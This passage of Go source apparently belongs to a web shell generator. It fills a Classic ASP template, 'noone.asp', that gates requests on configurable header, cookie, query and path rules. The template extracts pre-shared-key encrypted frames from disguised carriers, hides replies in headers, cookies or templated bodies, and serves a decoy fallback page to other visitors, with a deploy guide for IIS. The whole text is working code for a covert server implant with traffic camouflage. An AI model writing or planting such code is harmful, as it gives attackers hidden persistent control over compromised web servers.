            if (partStart + 1 < body.length && body[partStart] === 13 && body[partStart + 1] === 10) partStart += 2;
            var nextPos = nnIndexOfBytes(body, delim, partStart);
            if (nextPos < 0) break;
            var partEnd = nextPos;
            if (partEnd >= 2 && body[partEnd - 2] === 13 && body[partEnd - 1] === 10) partEnd -= 2;
            var hdrEnd = nnIndexOfBytes(body, sep, partStart);
            if (hdrEnd >= 0 && hdrEnd < partEnd) {
                var hdr = nnepBytesToStr(body, partStart, hdrEnd - partStart);
                if (nnHasDispName(hdr, fieldName)) {
                    return nnepSlice(body, hdrEnd + 4, partEnd - (hdrEnd + 4));
                }
            }
            pos = nextPos;
        }
        return null;
    }
    function nnDecodeBytes(raw, encoding) {
        if (!raw) return null;
        if (encoding === "raw") return raw;
        var s = nnTrim(nnepBytesToStr(raw, 0, raw.length));
        if (!s) return null;
        if (encoding === "hex") {
            if ((s.length %% 2) !== 0 || /[^0-9a-fA-F]/.test(s)) return null;
            return nnepHexToBytes(s);
        }
        if (encoding === "base64url") return nnepBase64ToBytes(s, true);
        if (encoding === "base64") return nnepBase64ToBytes(s, false);
        return null;
    }
    function nnEncodeBytes(raw, encoding) {
        if (!raw) return null;
        if (encoding === "raw") return raw;
        if (encoding === "hex") return nnepStrToBytes(nnepBytesToHex(raw));
        if (encoding === "base64url") return nnepStrToBytes(nnepBytesToBase64(raw, true));
        if (encoding === "base64") return nnepStrToBytes(nnepBytesToBase64(raw, false));
        return null;
    }
    function nnStatusText(code) {
        if (code === 200) return "200 OK";
        if (code === 201) return "201 Created";
        if (code === 202) return "202 Accepted";
        if (code === 204) return "204 No Content";
        if (code === 400) return "400 Bad Request";
        if (code === 403) return "403 Forbidden";
        if (code === 404) return "404 Not Found";
        if (code === 500) return "500 Internal Server Error";
        return String(code) + " Status";
    }
    function nnWriteFallback() {
        try { Response.Clear(); } catch (e) {}
        Response.Status = nnStatusText(NN_FB_STATUS);
        if (NN_FB_CT) Response.ContentType = NN_FB_CT;
        if (NN_FB_BODY) Response.Write(NN_FB_BODY);
    }

    var hdrMap = nnParseHeaders();
    var method = nnSv("REQUEST_METHOD") || "GET";
    var rawCT = nnSv("CONTENT_TYPE");
    if (!rawCT) {
        var ctVals = nnGetHeaderVals(hdrMap, "content-type");
        if (ctVals.length > 0) rawCT = ctVals[0];
    }
    var queryMap = nnParsePairs(nnSv("QUERY_STRING"), "&", true);
    var cookieMap = nnParsePairs(nnSv("HTTP_COOKIE") || (nnGetHeaderVals(hdrMap, "cookie")[0] || ""), ";", false);
    var reqPath = nnSv("URL") || "/";

    var gateOk = (method.toUpperCase() === NN_REQ_METHOD.toUpperCase());
    if (gateOk && NN_REQ_CT) {
        var semi = rawCT.indexOf(";");
        var media = nnTrim(semi >= 0 ? rawCT.substring(0, semi) : rawCT).toLowerCase();
        if (media !== NN_REQ_CT) gateOk = false;
    }
    var i, j;
    if (gateOk) {
        for (i = 0; i + 3 < NN_REQ_MATCH.length; i += 4) {
            var loc = NN_REQ_MATCH[i];
            var name = NN_REQ_MATCH[i + 1];
            var op = NN_REQ_MATCH[i + 2];
            var val = NN_REQ_MATCH[i + 3];
            var matched = false;
            if (loc === "header") {
                var hvs = nnGetHeaderVals(hdrMap, name);
                for (j = 0; j < hvs.length; j++) {
                    if (nnMatchVal(hvs[j], op, val)) { matched = true; break; }
                }
            } else if (loc === "query") {
                var qvs = queryMap[name];
                if (qvs) {
                    for (j = 0; j < qvs.length; j++) {
                        if (nnMatchVal(qvs[j], op, val)) { matched = true; break; }
                    }
                }
            } else if (loc === "cookie") {
                var cvs = cookieMap[name];
                if (cvs) {
                    for (j = 0; j < cvs.length; j++) {
                        if (nnMatchVal(cvs[j], op, val)) { matched = true; break; }
                    }
                }
            } else if (loc === "content_type") {
                matched = nnMatchVal(rawCT, op, val);
            } else if (loc === "path") {
                matched = nnMatchVal(reqPath, op, val);
            }
            if (!matched) { gateOk = false; break; }
        }
    }

    var outbound = null;
    if (gateOk) {
        var carrier = null;
        var isBody = (NN_REQ_CARRIER === "raw_body" || NN_REQ_CARRIER === "template" || NN_REQ_CARRIER === "form_field" || NN_REQ_CARRIER === "multipart_field");
        if (isBody) {
            var totalBytes = typeof Request.TotalBytes === "number" ? Request.TotalBytes : 0;
            if (totalBytes > 0 && totalBytes <= NN_MAX_REQ) {
                var rawBody = nnepAspBinToBytes(Request.BinaryRead(totalBytes));
                if (NN_REQ_CARRIER === "raw_body") {
                    carrier = rawBody;
                } else if (NN_REQ_CARRIER === "template") {
                    carrier = nnExtractAnchored(rawBody, NN_REQ_LEFT, NN_REQ_RIGHT);
                } else if (NN_REQ_CARRIER === "form_field") {
                    var fm = nnParsePairs(nnepBytesToStr(rawBody, 0, rawBody.length), "&", true);
                    if (fm[NN_REQ_FIELD] && fm[NN_REQ_FIELD].length > 0) carrier = nnepStrToBytes(fm[NN_REQ_FIELD][0]);
                } else if (NN_REQ_CARRIER === "multipart_field") {
                    carrier = nnExtractMultipart(rawBody, rawCT, NN_REQ_FIELD);
                }
            }
        } else if (NN_REQ_CARRIER === "header") {
            var chv = nnGetHeaderVals(hdrMap, NN_REQ_FIELD);
            if (chv.length > 0 && chv[0].length <= NN_MAX_NON_BODY) carrier = nnepStrToBytes(chv[0]);
        } else if (NN_REQ_CARRIER === "cookie") {
            var ccv = cookieMap[NN_REQ_FIELD];
            if (ccv && ccv.length > 0 && ccv[0].length <= NN_MAX_NON_BODY) carrier = nnepStrToBytes(ccv[0]);
        } else if (NN_REQ_CARRIER === "query") {
            var cqv = queryMap[NN_REQ_FIELD];
            if (cqv && cqv.length > 0 && cqv[0].length <= NN_MAX_NON_BODY) carrier = nnepStrToBytes(cqv[0]);
        }

        var wire = nnDecodeBytes(carrier, NN_REQ_ENC);
        if (wire && wire.length >= NN_MIN_FRAME && wire.length <= NN_MAX_WIRE) {
            var conn = new NoOneConnector(nnepHexToBytes(NN_PSK_HEX));
            conn.installedOnly = true;
            var nowSec = (typeof NNEP_NOW_OVERRIDE === "number") ? NNEP_NOW_OVERRIDE : Math.floor((new Date()).getTime() / 1000);
            outbound = conn.handleInboundFrame(wire, nowSec);
        }
    }

    if (outbound !== null) {
        var enc = nnEncodeBytes(outbound, NN_RESP_ENC);
        try { Response.Clear(); } catch (e) {}
        if (!enc || ((NN_RESP_CARRIER === "header" || NN_RESP_CARRIER === "cookie") && enc.length > NN_MAX_NON_BODY)) {
            Response.Status = "500 Internal Server Error";
            return;
        }
        Response.Status = nnStatusText(NN_RESP_STATUS);
        if (!NN_RESP_HAS_CC) Response.AddHeader("Cache-Control", "no-store");
        for (i = 0; i + 1 < NN_RESP_HEADERS.length; i += 2) {
            Response.AddHeader(NN_RESP_HEADERS[i], NN_RESP_HEADERS[i + 1]);
        }
        if (NN_RESP_CT) Response.ContentType = NN_RESP_CT;
        var respBody = [];
        if (NN_RESP_CARRIER === "raw_body") {
            respBody = enc;
        } else if (NN_RESP_CARRIER === "template") {
            respBody = nnepConcat(nnepConcat(nnepStrToBytes(NN_RESP_PREFIX), enc), nnepStrToBytes(NN_RESP_SUFFIX));
        } else if (NN_RESP_CARRIER === "header") {
            Response.AddHeader(NN_RESP_FIELD, nnepBytesToStr(enc, 0, enc.length));
        } else if (NN_RESP_CARRIER === "cookie") {
            Response.AddHeader("Set-Cookie", NN_RESP_FIELD + "=" + nnepBytesToStr(enc, 0, enc.length) + "; Path=/; HttpOnly");
        }
        Response.AddHeader("Content-Length", String(respBody.length));
        if (respBody.length > 0) Response.BinaryWrite(nnepAspBytesToBin(respBody));
        return;
    }

    nnWriteFallback();
})();
// END HTTP ADAPTER`,
		quoteScriptBlockDoubleString(pskHex),
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		quoteScriptBlockDoubleString(tp.Request.Method),
		quoteScriptBlockDoubleString(reqCT),
		formatES3StringArray(flattenMatchRules(tp.Request.Match)),
		quoteScriptBlockDoubleString(tp.Request.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Request.Carrier.FieldName),
		quoteScriptBlockDoubleString(tp.Request.Carrier.LeftAnchor),
		quoteScriptBlockDoubleString(tp.Request.Carrier.RightAnchor),
		quoteScriptBlockDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		quoteScriptBlockDoubleString(tp.Response.ContentType),
		formatES3StringArray(flattenHeaderPairs(tp.Response.Headers)),
		hasCacheControlHeader(tp.Response.Headers),
		quoteScriptBlockDoubleString(tp.Response.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Response.Carrier.FieldName),
		quoteScriptBlockDoubleString(respPrefix),
		quoteScriptBlockDoubleString(respSuffix),
		quoteScriptBlockDoubleString(tp.Response.Encoding),
		tp.Response.FallbackStatus,
		quoteScriptBlockDoubleString(tp.Response.FallbackContentType),
		quoteScriptBlockDoubleString(tp.Response.FallbackBody),
	)

	const beginMarker = "// BEGIN HTTP ADAPTER"
	const endMarker = "// END HTTP ADAPTER"
	startIdx := strings.Index(src, beginMarker)
	endIdx := strings.Index(src, endMarker)
	content := src
	if startIdx >= 0 && endIdx > startIdx {
		content = src[:startIdx] + adapter + src[endIdx+len(endMarker):]
	}

	base := generateASP(pskHex, aspBytes)
	deployGuide := base.DeployGuide + "\n5. IIS Classic ASP defaults to `AspMaxRequestEntityAllowed = 204800` (200 KiB); for large payloads under encoded TrafficProfiles, raise `system.webServer/asp/limits/@maxRequestEntityAllowed` in IIS configuration."
	return &GeneratedScript{
		Runtime:       "asp",
		Profile:       "standalone",
		Filename:      "noone.asp",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   deployGuide,
		RollbackGuide: base.RollbackGuide,
		SHA256:        sha256HexString(content),
	}
}
